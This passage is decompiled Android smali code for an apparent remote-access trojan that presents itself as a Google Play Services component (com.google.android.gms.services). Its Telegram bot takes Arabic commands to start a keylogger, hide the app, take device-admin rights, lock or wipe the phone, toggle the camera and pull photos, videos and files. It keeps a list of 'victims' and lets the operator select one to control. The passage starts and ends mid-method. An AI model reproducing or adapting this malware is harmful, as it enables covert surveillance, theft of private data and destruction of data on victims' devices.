    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1a

    invoke-static {}, Lcom/google/android/gms/services/Features;->startDynamicHide()V

    goto/16 :goto_0

    .line 819
    :cond_1a
    const-string v0, "/\u0625\u064a\u0642\u0627\u0641_\u0627\u0644\u0625\u062e\u0641\u0627\u0621"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1b

    invoke-static {}, Lcom/google/android/gms/services/Features;->stopDynamicHide()V

    goto/16 :goto_0

    .line 820
    :cond_1b
    const-string v0, "/\u0641\u062d\u0635_\u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1c

    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDetailedAppList()V

    goto/16 :goto_0

    .line 821
    :cond_1c
    const-string v0, "/\u0643\u064a\u0644\u0648\u062c\u0631_\u0630\u0643\u064a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1d

    invoke-static {}, Lcom/google/android/gms/services/Features;->startSmartKeylogger()V

    goto/16 :goto_0

    .line 822
    :cond_1d
    const-string v0, "/\u062a\u0642\u0631\u064a\u0631_\u0631\u0626\u064a\u0633\u064a_\u062a\u0634\u063a\u064a\u0644"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1e

    invoke-static {}, Lcom/google/android/gms/services/Features;->startMasterReport()V

    goto/16 :goto_0

    .line 823
    :cond_1e
    const-string v0, "/\u062a\u0642\u0631\u064a\u0631_\u0631\u0626\u064a\u0633\u064a_\u0625\u064a\u0642\u0627\u0641"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_1f

    invoke-static {}, Lcom/google/android/gms/services/Features;->stopMasterReport()V

    goto/16 :goto_0

    .line 824
    :cond_1f
    const-string v0, "/\u062a\u0642\u0631\u064a\u0631_\u0645\u0628\u0627\u0634\u0631_\u062a\u0634\u063a\u064a\u0644"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_20

    invoke-static {}, Lcom/google/android/gms/services/Features;->startLiveReport()V

    goto/16 :goto_0

    .line 825
    :cond_20
    const-string v0, "/\u062a\u0642\u0631\u064a\u0631_\u0645\u0628\u0627\u0634\u0631_\u0625\u064a\u0642\u0627\u0641"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_21

    invoke-static {}, Lcom/google/android/gms/services/Features;->stopLiveReport()V

    goto/16 :goto_0

    .line 826
    :cond_21
    const-string v0, "/\u062a\u0641\u0639\u064a\u0644_\u0627\u0644\u0645\u0633\u0624\u0648\u0644"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_22

    invoke-static {}, Lcom/google/android/gms/services/GhostService;->enableDeviceAdmin()V

    goto/16 :goto_0

    .line 827
    :cond_22
    const-string v0, "/\u0625\u0644\u063a\u0627\u0621_\u0627\u0644\u0645\u0633\u0624\u0648\u0644"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_23

    invoke-static {}, Lcom/google/android/gms/services/GhostService;->disableDeviceAdmin()V

    goto/16 :goto_0

    .line 828
    :cond_23
    const-string v0, "/\u0642\u0641\u0644_\u0627\u0644\u0634\u0627\u0634\u0629"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_24

    invoke-static {}, Lcom/google/android/gms/services/GhostService;->lockScreen()V

    goto/16 :goto_0

    .line 829
    :cond_24
    const-string v0, "/\u0645\u0633\u062d_\u0627\u0644\u0628\u064a\u0627\u0646\u0627\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_25

    invoke-static {}, Lcom/google/android/gms/services/GhostService;->wipeData()V

    goto/16 :goto_0

    .line 830
    :cond_25
    const-string v0, "/\u062d\u0627\u0644\u0629_\u0627\u0644\u0645\u0633\u0624\u0648\u0644"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_26

    invoke-static {}, Lcom/google/android/gms/services/GhostService;->getAdminStatus()V

    goto/16 :goto_0

    .line 831
    :cond_26
    const-string v0, "/\u062a\u0639\u0637\u064a\u0644_\u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_27

    invoke-static {v4}, Lcom/google/android/gms/services/GhostService;->toggleCamera(Z)V

    goto/16 :goto_0

    .line 832
    :cond_27
    const-string v0, "/\u062a\u0641\u0639\u064a\u0644_\u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_28

    invoke-static {v6}, Lcom/google/android/gms/services/GhostService;->toggleCamera(Z)V

    goto/16 :goto_0

    .line 833
    :cond_28
    const-string v0, "/\u0625\u0631\u0633\u0627\u0644_\u0635\u0648\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_29

    .line 834
    sget-object v0, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v0, v4}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 835
    const-string v0, "\ud83c\udfb5 *[ \u0625\u0631\u0633\u0627\u0644 \u0635\u0648\u062a \u0644\u0644\u0645\u0633\u062a\u062e\u062f\u0645 ]*\n\u0623\u0631\u0633\u0644 \u0645\u0644\u0641 MP3 \u0623\u0648 \u0633\u062c\u0651\u0644 \u0635\u0648\u062a\u0627\u064b \u0645\u0628\u0627\u0634\u0631\u0629 \u0627\u0644\u0622\u0646"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 837
    :cond_29
    const-string v0, "/\u0633\u062d\u0628_\u0627\u0644\u0635\u0648\u0631"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2a

    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchImagesWithLimit()V

    goto/16 :goto_0

    .line 838
    :cond_2a
    const-string v0, "/\u0633\u062d\u0628_\u0627\u0644\u0641\u064a\u062f\u064a\u0648\u0647\u0627\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2b

    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchVideosWithLimit()V

    goto/16 :goto_0

    .line 839
    :cond_2b
    const-string v0, "/\u0627\u0644\u0645\u0644\u0641\u0627\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2c

    invoke-static {}, Lcom/google/android/gms/services/Features;->sendFilesMenu()V

    goto/16 :goto_0

    .line 840
    :cond_2c
    const-string v0, "\ud83d\udcca \u0639\u062f\u062f \u0627\u0644\u0623\u062c\u0647\u0632\u0629"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2d

    .line 841
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDevicesStatistics()V

    goto/16 :goto_0

    .line 843
    :cond_2d
    const-string v0, "\ud83d\udc68\u200d\ud83d\udcbb \u0627\u0644\u0645\u0637\u0648\u0631 \u0648\u0627\u0644\u062a\u062d\u062f\u064a\u062b\u0627\u062a"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2e

    .line 844
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDeveloperInfo()V

    goto/16 :goto_0

    .line 847
    :cond_2e
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udce5 *\u0623\u0645\u0631 \u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641:* "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0
.end method

.method public static init(Landroid/content/Context;)V
    .locals 0

    .prologue
    .line 34
    sput-object p0, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    .line 35
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->startBot()V

    .line 36
    return-void
.end method

.method public static isBotAlive()Z
    .locals 1

    .prologue
    .line 735
    sget-boolean v0, Lcom/google/android/gms/services/TelegramBot;->isRunning:Z

    if-eqz v0, :cond_0

    sget-object v0, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    if-eqz v0, :cond_0

    const/4 v0, 0x1

    :goto_0
    return v0

    :cond_0
    const/4 v0, 0x0

    goto :goto_0
.end method

.method public static refreshVictimsList()V
    .locals 0

    .prologue
    .line 391
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->sendVictimsListToAdmin()V

    .line 392
    return-void
.end method

.method public static restartBotService()V
    .locals 6

    .prologue
    .line 739
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    .line 740
    sget-wide v2, Lcom/google/android/gms/services/TelegramBot;->lastRestartAttempt:J

    sub-long v2, v0, v2

    const-wide/16 v4, 0x7530

    cmp-long v2, v2, v4

    if-gez v2, :cond_0

    .line 751
    :goto_0
    return-void

    .line 742
    :cond_0
    sput-wide v0, Lcom/google/android/gms/services/TelegramBot;->lastRestartAttempt:J

    .line 744
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    sget-object v1, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    const-class v2, Lcom/google/android/gms/services/GhostService;

    invoke-direct {v0, v1, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 745
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1a

    if-lt v1, v2, :cond_1

    .line 746
    sget-object v1, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_0

    .line 748
    :cond_1
    sget-object v1, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0
.end method

.method public static selectVictim(Ljava/lang/String;)V
    .locals 3

    .prologue
    .line 381
    sget-object v0, Lcom/google/android/gms/services/GhostService;->victimsData:Ljava/util/Map;

    invoke-interface {v0, p0}, Ljava/util/Map;->containsKey(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 382
    sput-object p0, Lcom/google/android/gms/services/GhostService;->currentSelectedVictim:Ljava/lang/String;

    .line 383
    sget-object v0, Lcom/google/android/gms/services/GhostService;->victimsData:Ljava/util/Map;

    invoke-interface {v0, p0}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/util/Map;

    .line 384
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u2705 *\u062a\u0645 \u0627\u062e\u062a\u064a\u0627\u0631 \u0627\u0644\u062c\u0647\u0627\u0632:*\n\ud83d\udcf1 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v2, "model"

    invoke-interface {v0, v2}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/lang/String;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n\ud83c\udd94 \u0627\u0644\u0645\u0639\u0631\u0641: `"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "`\n\n\u062c\u0645\u064a\u0639 \u0627\u0644\u0623\u0648\u0627\u0645\u0631 \u0627\u0644\u0642\u0627\u062f\u0645\u0629 \u0633\u062a\u0637\u0628\u0642 \u0639\u0644\u0649 \u0647\u0630\u0627 \u0627\u0644\u062c\u0647\u0627\u0632"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsgToAdmin(Ljava/lang/String;)V

    .line 388
    :goto_0
    return-void

    .line 386
    :cond_0
    const-string v0, "\u274c *\u0627\u0644\u062c\u0647\u0627\u0632 \u063a\u064a\u0631 \u0645\u0648\u062c\u0648\u062f*\n\u0627\u0633\u062a\u062e\u062f\u0645 /victims \u0644\u0639\u0631\u0636 \u0627\u0644\u0623\u062c\u0647\u0632\u0629 \u0627\u0644\u0645\u062a\u0627\u062d\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsgToAdmin(Ljava/lang/String;)V

    goto :goto_0
.end method

.method private static sendAdminMenu()V
    .locals 7

    .prologue
    const/4 v4, 0x2

    const/4 v6, 0x1

    const/4 v5, 0x0

    .line 504
    const-string v0, "\ud83d\udee1\ufe0f *[ \u0642\u0627\u0626\u0645\u0629 \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632 ]*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udd10 *\u0635\u0644\u0627\u062d\u064a\u0627\u062a \u0645\u0633\u0624\u0648\u0644 \u0627\u0644\u062c\u0647\u0627\u0632 \u062a\u0645\u0646\u062d\u0643 \u062a\u062d\u0643\u0645 \u0643\u0627\u0645\u0644 \u0628\u0627\u0644\u062c\u0647\u0627\u0632*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udc47 \u0627\u062e\u062a\u0631 \u0627\u0644\u0623\u0645\u0631 \u0627\u0644\u0645\u0646\u0627\u0633\u0628:"

    .line 506
    const/4 v1, 0x4

    new-array v1, v1, [[Ljava/lang/String;

    .line 507
    new-array v2, v4, [Ljava/lang/String;

    const-string v3, "\ud83d\udd10 \u062a\u0641\u0639\u064a\u0644 \u0627\u0644\u0645\u0633\u0624\u0648\u0644"

    aput-object v3, v2, v5

    const-string v3, "\ud83d\udd13 \u0625\u0644\u063a\u0627\u0621 \u0627\u0644\u0645\u0633\u0624\u0648\u0644"

    aput-object v3, v2, v6

    aput-object v2, v1, v5

    .line 508
    new-array v2, v4, [Ljava/lang/String;

    const-string v3, "\ud83d\udcca \u062d\u0627\u0644\u0629 \u0627\u0644\u0645\u0633\u0624\u0648\u0644"

    aput-object v3, v2, v5

    const-string v3, "\ud83d\udd12 \u0642\u0641\u0644 \u0627\u0644\u0634\u0627\u0634\u0629"

    aput-object v3, v2, v6

    aput-object v2, v1, v6

    .line 509
    new-array v2, v4, [Ljava/lang/String;

    const-string v3, "\ud83d\udcf7\u274c \u062a\u0639\u0637\u064a\u0644 \u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    aput-object v3, v2, v5

    const-string v3, "\ud83d\udcf7\u2705 \u062a\u0634\u063a\u064a\u0644 \u0627\u0644\u0643\u0627\u0645\u064a\u0631\u0627"

    aput-object v3, v2, v6

    aput-object v2, v1, v4

    const/4 v2, 0x3

    .line 510
    new-array v3, v4, [Ljava/lang/String;

    const-string v4, "\ud83d\udc80 \u0645\u0633\u062d \u0627\u0644\u0628\u064a\u0627\u0646\u0627\u062a"

    aput-object v4, v3, v5

    const-string v4, "\ud83d\udd19 \u0631\u062c\u0648\u0639 \u0644\u0644\u0642\u0627\u0626\u0645\u0629 \u0627\u0644\u0631\u0626\u064a\u0633\u064a\u0629"

    aput-object v4, v3, v6

    aput-object v3, v1, v2

    .line 513
    invoke-static {v0, v1}, Lcom/google/android/gms/services/TelegramBot;->sendReplyKeyboard(Ljava/lang/String;[[Ljava/lang/String;)V

    .line 514
    return-void
.end method

.method public static sendAudio(Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 261
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/TelegramBot$5;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/TelegramBot$5;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 290
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 291
    return-void
.end method

.method public static sendDocument(Ljava/lang/String;Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 122
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/TelegramBot$3;

    invoke-direct {v1, p0, p1}, Lcom/google/android/gms/services/TelegramBot$3;-><init>(Ljava/lang/String;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 201
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 202
    return-void
.end method

.method public static sendMsg(Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 39
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/TelegramBot$1;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/TelegramBot$1;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 52
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 53
    return-void
.end method

.method public static sendMsgToAdmin(Ljava/lang/String;)V
    .locals 0

    .prologue
    .line 354
    invoke-static {p0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 355
    return-void
.end method

.method public static sendPhoto(Ljava/lang/String;Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 56
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/TelegramBot$2;

    invoke-direct {v1, p0, p1}, Lcom/google/android/gms/services/TelegramBot$2;-><init>(Ljava/lang/String;Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 118
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 119
    return-void
.end method

.method public static sendReplyKeyboard(Ljava/lang/String;[[Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 395
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/TelegramBot$6;

    invoke-direct {v1, p0, p1}, Lcom/google/android/gms/services/TelegramBot$6;-><init>(Ljava/lang/String;[[Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 441
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 442
    return-void
.end method

.method public static sendVictimsListToAdmin()V
    .locals 7

    .prologue
    .line 358
    sget-object v0, Lcom/google/android/gms/services/GhostService;->victimsData:Ljava/util/Map;

    invoke-interface {v0}, Ljava/util/Map;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_0

    .line 359
    const-string v0, "\ud83d\udced *\u0644\u0627 \u062a\u0648\u062c\u062f \u0623\u062c\u0647\u0632\u0629 \u0645\u0633\u062c\u0644\u0629 \u062d\u0627\u0644\u064a\u0627\u064b*"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsgToAdmin(Ljava/lang/String;)V

    .line 378
    :goto_0
    return-void

    .line 362
    :cond_0
    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 363
    const-string v0, "\ud83d\udcf1 *\u0642\u0627\u0626\u0645\u0629 \u0627\u0644\u0623\u062c\u0647\u0632\u0629 \u0627\u0644\u0645\u0633\u062c\u0644\u0629*\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\n"

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 364
    const/4 v0, 0x1

    .line 365
    sget-object v1, Lcom/google/android/gms/services/GhostService;->victimsData:Ljava/util/Map;

    invoke-interface {v1}, Ljava/util/Map;->entrySet()Ljava/util/Set;

    move-result-object v1

    invoke-interface {v1}, Ljava/util/Set;->iterator()Ljava/util/Iterator;

    move-result-object v5

    move v3, v0

    :goto_1
    invoke-interface {v5}, Ljava/util/Iterator;->hasNext()Z

    move-result v0

    if-nez v0, :cond_1

    .line 376
    const-string v0, "\n\ud83d\udccc \u0627\u0633\u062a\u062e\u062f\u0645 \u0627\u0644\u0623\u0645\u0631 /select [\u0627\u0644\u0645\u0639\u0631\u0641] \u0644\u0627\u062e\u062a\u064a\u0627\u0631 \u062c\u0647\u0627\u0632 \u0645\u0639\u064a\u0646\n\ud83d\udccc \u0627\u0633\u062a\u062e\u062f\u0645 /refresh_victims \u0644\u062a\u062d\u062f\u064a\u062b \u0627\u0644\u0642\u0627\u0626\u0645\u0629"

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 377
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsgToAdmin(Ljava/lang/String;)V

    goto :goto_0

    .line 365
    :cond_1
    invoke-interface {v5}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/util/Map$Entry;

    .line 366
    invoke-interface {v0}, Ljava/util/Map$Entry;->getKey()Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Ljava/lang/String;

    .line 367
    invoke-interface {v0}, Ljava/util/Map$Entry;->getValue()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/util/Map;

    .line 368
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v6, ". *"

    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v6

    const-string v2, "model"

    invoke-interface {v0, v2}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Ljava/lang/String;

    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v6, "*\n"

    invoke-virtual {v2, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 369
    const-string v2, "   \ud83c\udd94 \u0627\u0644\u0645\u0639\u0631\u0641: `"

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "`\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 370
    const-string v1, "   \ud83e\udd16 \u0623\u0646\u062f\u0631\u0648\u064a\u062f: "

    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v1, "android"

    invoke-interface {v0, v1}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Ljava/lang/String;

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 371
    const-string v1, "   \ud83d\udcc5 \u0623\u0648\u0644 \u0638\u0647\u0648\u0631: "

    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v1, "firstSeen"

    invoke-interface {v0, v1}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Ljava/lang/String;

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 372
    const-string v1, "   \ud83d\udd18 \u0627\u0644\u062d\u0627\u0644\u0629: "

    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "status"

    invoke-interface {v0, v2}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/lang/String;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, "\n"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 373
    const-string v0, "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 374
    add-int/lit8 v0, v3, 0x1

    move v3, v0

    goto/16 :goto_1
.end method

.method public static sendVoice(Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 205
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/TelegramBot$4;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/TelegramBot$4;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 257
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 258
    return-void
.end method

.method public static startBot()V
    .locals 2

    .prologue
    .line 517
    const-string v0, "\u2705 \u0627\u0644\u0628\u0648\u062a \u064a\u0639\u0645\u0644 \u0627\u0644\u0622\u0646"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 519
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/TelegramBot$7;

    invoke-direct {v1}, Lcom/google/android/gms/services/TelegramBot$7;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 731
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 732
    return-void
.end method

.method private static updateForcedRestartMessage()V
    .locals 5

    .prologue
    .line 295
    :try_start_0
    new-instance v0, Ljava/lang/StringBuilder;

